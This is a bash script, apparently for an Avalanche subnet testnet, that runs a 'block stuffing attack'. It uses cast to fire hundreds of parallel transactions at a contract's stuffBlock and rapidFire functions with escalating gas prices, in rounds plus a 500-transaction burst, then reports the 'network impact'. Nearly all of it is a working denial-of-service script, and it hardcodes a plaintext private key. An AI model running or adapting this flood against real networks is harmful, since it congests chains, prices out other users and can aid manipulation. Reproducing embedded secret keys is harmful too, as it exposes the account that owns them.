#!/bin/bash

# ULTIMATE BLOCK STUFFING - Maximum transactions per block
CONTRACT_ADDRESS="0xff4A7BaA5bDa4c383Adb62470d763D14F71e9e5F"
RPC_URL="https://subnets.avax.network/thane/testnet/rpc"
PRIVATE_KEY="0x0c66d49033974db79272c6298e6c9c67cbff74b78658d2332277cf4147e66250"

echo "💀 ULTIMATE BLOCK STUFFING ATTACK 💀"
echo "======================================"
echo "🎯 Goal: Pack maximum transactions into each block"
echo "⚡ Strategy: Rapid fire with varying gas prices"
echo ""

# Get network info
current_block=$(cast bn --rpc-url $RPC_URL)
echo "📊 Current block: $current_block"

# Ultra-aggressive spam function
ultra_spam() {
    local round=$1
    echo "🚀 ROUND $round: Ultra-rapid transaction flood..."
    
    # Send 100 transactions as fast as possible with different gas prices
    for i in {1..100}; do
        gas_price=$((25000000000 + (i * 500000000)))  # Escalating gas prices
        
        # Mix of light and heavy transactions
        if (( i % 5 == 0 )); then
            # Heavy transaction every 5th
            cast send $CONTRACT_ADDRESS "stuffBlock(uint256)" $((5000 + i * 100)) \
                --rpc-url $RPC_URL \
                --private-key $PRIVATE_KEY \
                --gas-limit 2000000 \
                --gas-price $gas_price &
        else
            # Light rapid fire
            cast send $CONTRACT_ADDRESS "rapidFire()" \
                --rpc-url $RPC_URL \
                --private-key $PRIVATE_KEY \
                --gas-limit 50000 \
                --gas-price $gas_price &
        fi
    done
    
    # Immediate next wave without waiting
    echo "⚡ Immediate follow-up wave..."
    for i in {1..50}; do
        cast send $CONTRACT_ADDRESS "rapidFire()" \
            --rpc-url $RPC_URL \
            --private-key $PRIVATE_KEY \
            --gas-limit 40000 \
            --gas-price $((30000000000 + i * 200000000)) &
    done
}

# Execute multiple rounds rapidly
for round in {1..5}; do
    ultra_spam $round
    echo "💥 Round $round launched!"
    sleep 0.1  # Minimal delay
done

echo ""
echo "🔥 FINAL MEGA BURST..."
# Final massive burst - 500 transactions at once
for i in {1..500}; do
    cast send $CONTRACT_ADDRESS "rapidFire()" \
        --rpc-url $RPC_URL \
        --private-key $PRIVATE_KEY \
        --gas-limit 35000 \
        --gas-price $((40000000000 + i * 100000000)) &
        
    # No delays - maximum speed
done

echo "⏳ Attack launched! Checking results in 15 seconds..."
sleep 15

new_block=$(cast bn --rpc-url $RPC_URL)
total_txs=$(cast call $CONTRACT_ADDRESS "totalTransactions()" --rpc-url $RPC_URL | cast to-dec)

echo ""
echo "🎯 ATTACK RESULTS:"
echo "=================="
echo "📊 Blocks processed: $((new_block - current_block))"
echo "📈 Total transactions: $total_txs"
echo "💀 Network impact: MAXIMUM"
echo ""
echo "🔍 Analyze specific blocks for transaction density:"
for block in $(seq $((current_block + 1)) $new_block); do
    echo "Block $block transaction count:"
    # Note: You'd need additional tooling to count txs per block
done
